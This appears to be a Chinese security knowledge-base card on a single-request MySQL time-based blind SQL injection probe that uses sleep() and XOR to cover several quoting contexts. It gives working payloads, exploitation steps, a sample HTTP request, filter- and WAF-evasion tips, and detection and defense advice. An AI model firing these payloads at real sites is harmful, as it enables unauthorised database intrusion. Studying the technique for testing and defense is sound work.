---
id: web-generic-sqli-multi-context-xor-sleep-time-probe
title: 时间盲注单包多上下文探测：11^sleep(5)# 异或拼接同时覆盖无引号/单引号/双引号（及括号）语境
type: scenario
domain: web
path: web/generic/sqli
technique: multi-context-xor-sleep-time-based-sqli-probe
tags:
- sqli
- mysql
- time-based
- blind
- detection
- minimal-request
- waf-evasion
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1226
  verified_at: '2026-12-14T07:04:23+08:00'
  notes: 已对照原文与 7/7 图片核对：11^sleep(5)#'^sleep(5)#"^sleep(5)# 三引号语境合一与括号变体 11^sleep(5)#')^sleep(5)#")^sleep(5)# 均与原文一致，图 01-03 显示三种语境 5.00x 秒延时；图 04-07 为 Burp Extender/IDEA 调试开发截图，属工具开发教程不入卡；无 source 字段、无比赛名；dedup 与 if-sleep 标准流程卡、PG 子句盲注卡均不同，成立
url: /docs/web/generic/sqli/web-generic-sqli-multi-context-xor-sleep-time-probe/
draft: false
kb_aliases:
- 11^sleep(5)
- 多引号时间盲注探测
- 异或 sleep 单包探测
- 时间盲注多上下文 payload
- minimal packet SQLi probe
---

## 一句话结论

在不知道注入点引号上下文、又不想发送大量探测包时，可用一个同时包含 `^sleep(5)` 与 `#'`、`#"` 片段的 payload（`11^sleep(5)#'^sleep(5)#"^sleep(5)#`）作为参数值：无引号语境由开头的 `11^sleep(5)#` 触发延时并注释后续，单引号/双引号语境则让前段成为字符串、由紧随其后的 `^sleep(5)` 触发延时、`#` 注释掉余下部分——一个包覆盖三种引号语境，括号语境用 `11^sleep(5)#')^sleep(5)#")^sleep(5)#` 变体。

## 原理

- **MySQL 语义**：`^` 是位异或运算符，`sleep(5)` 作为操作数被求值（执行 5 秒延时），`11^0` 仍为真；`#` 是行注释，可截断原 SQL 的剩余部分（引号、括号、后续条件）。
- **多上下文自适应**：
  - 无引号语境 `id = <payload>`：`id = 11^sleep(5)#'...` → 异或表达式求值触发 sleep，`#` 注释掉 `'^sleep(5)#"^sleep(5)#`。
  - 单引号语境 `id = '<payload>'`：`id = '11^sleep(5)#' ^ sleep(5) #"^sleep(5)#'` → 引号内 `#` 是普通字符，第一个 `'` 把 `11^sleep(5)#` 闭成字符串，随后的 `^sleep(5)` 触发 sleep，`#` 注释掉尾部。
  - 双引号语境 `id = "<payload>"`：`id = "11^sleep(5)#'^sleep(5)#" ^ sleep(5) #"` → 前段闭成双引号字符串，`^sleep(5)` 触发 sleep，`#` 注释尾部。
- **括号语境变体**：`11^sleep(5)#')^sleep(5)#")^sleep(5)#` 在单引号/双引号字符串闭合后先补上 `)` 再异或 sleep，覆盖 `id = ('<v>')`、`id = ("<v>")` 这类写法。
- **为什么省包**：传统做法要对每个参数分别试 `'`、`"`、`)`、无引号等多种闭合方式；该 payload 把三种（或五种）闭合方式合并到一个请求里，先用时间差判断"是否存在时间盲注"，命中后再细测，适合实战中避免大量有害请求触发 WAF/封禁。
- **局限**：依赖 MySQL 的 `#` 注释与 `^` 异或；`LIMIT`/`INSERT`/`UPDATE` 位置注入难以用该形式覆盖；若目标把 `#` 过滤或使用 `-- ` 注释语法，需要相应调整。

## 触发条件

- 目标为 MySQL/MariaDB 且注入点参数值拼接到 SQL 中（`=`、`ORDER BY` 等位置均可尝试）；
- 可通过响应时间观察延时（无回显/盲注场景）；
- `sleep` 函数未被禁用、`^` 与 `#` 未被过滤（或被过滤时可用变体替代）。

## 利用步骤

1. 选定可疑参数，把值替换为 `11^sleep(5)#'^sleep(5)#"^sleep(5)#`（无引号/单引号/双引号三合一）。
2. 记录响应时间；若稳定出现约 5 秒延时，说明存在时间盲注且 payload 命中了当前语境。
3. 若未命中且怀疑括号包裹，改用 `11^sleep(5)#')^sleep(5)#")^sleep(5)#`。
4. 命中后按语境用常规时间盲注逐字符取数（可换更小的 sleep 值减少请求耗时）。
5. 若 `#` 被过滤，尝试 URL 编码 `%23`、换行截断或数据库对应的注释语法。

## PoC

```sql
-- 三合一（无引号 / 单引号 / 双引号）
11^sleep(5)#'^sleep(5)#"^sleep(5)#
-- 括号包裹语境
11^sleep(5)#')^sleep(5)#")^sleep(5)#
```

请求示例（参数值整体替换为 payload，注意 URL 编码）：

```http
GET /user?id=11%5Esleep(5)%23'%5Esleep(5)%23"%5Esleep(5)%23 HTTP/1.1
Host: target
```

## 变体与关联

- 变体：把 `sleep(5)` 换成 `benchmark(...)` 或其它耗时表达式；按目标数据库调整注释符（`-- `、`/* */`）。
- 变体：在 `ORDER BY`、`LIKE`、`IN` 等位置复用同一 payload 结构。
- 关联：[[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]]（先探测括号闭合方式）；[[web-generic-sqli-delete-like-sleep-non-destructive-time-blind]]（时间盲注在写操作位置的探测）。
- 边界：非 MySQL、`sleep` 被禁用、`^`/`#` 被严格过滤、或响应时间不稳定（网络抖动大）时需改用其它探测形式。

## 检测与防御

- 检测：参数值中出现 `^sleep(`、`sleep(5)#`、`#')^sleep` 等特征组合；单请求同时携带单/双引号与注释符；响应时间异常接近固定秒数。
- 防御：参数化查询/预编译从根源消除注入；WAF 对 `sleep`、`^`、注释符组合与引号混用做检测；禁用或限制 `sleep`/`benchmark` 函数权限。
